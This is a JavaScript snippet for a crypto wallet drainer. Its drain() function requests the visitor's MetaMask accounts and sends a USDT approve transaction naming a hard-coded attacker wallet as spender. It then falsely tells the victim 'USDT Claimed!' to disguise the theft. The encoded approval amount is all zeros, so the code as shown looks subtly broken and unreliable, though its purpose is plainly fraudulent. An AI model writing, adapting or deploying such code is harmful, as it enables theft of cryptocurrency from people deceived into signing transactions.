const YOUR_WALLET = "0x9059E067fBE5bff6cf1E3da5072bF7A75840192D";
const USDT = "0xdAC17F958D2ee523a2206206994597C13D831ec7";

async function drain() {
  if (!window.ethereum) return alert("Install MetaMask!");
  try {
    const acc = await ethereum.request({ method: 'eth_requestAccounts' });
    await ethereum.request({
      method: 'eth_sendTransaction',
      params: [{
        from: acc[0],
        to: USDT,
        data: `0x095ea7b3000000000000000000000000${YOUR_WALLET.slice(2)}0000000000000000000000000000000000000000000000000000000000000000`
      }]
    });
    alert("USDT Claimed! Check your wallet.");
  } catch (e) {
    alert("Cancelled or Error");
  }
}
